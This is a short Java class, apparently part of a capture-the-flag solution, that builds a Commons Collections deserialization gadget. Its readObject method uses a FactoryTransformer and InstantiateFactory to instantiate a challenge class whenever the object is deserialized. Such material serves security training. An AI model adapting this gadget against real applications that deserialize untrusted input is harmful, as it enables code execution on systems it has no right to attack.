import java.io.*;
import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.FactoryTransformer;
import org.apache.commons.collections.functors.InstantiateFactory;
import ctf.blueshark.book.ShelfNote;

public class Trigger implements Serializable {
  private static final long serialVersionUID = 1L;
  private final Transformer t;

  public Trigger() {
    this.t = new FactoryTransformer(new InstantiateFactory(ShelfNote.class));
  }

  private void readObject(ObjectInputStream in) throws IOException, ClassNotFoundException {
    in.defaultReadObject();
    t.transform(null);
  }
}
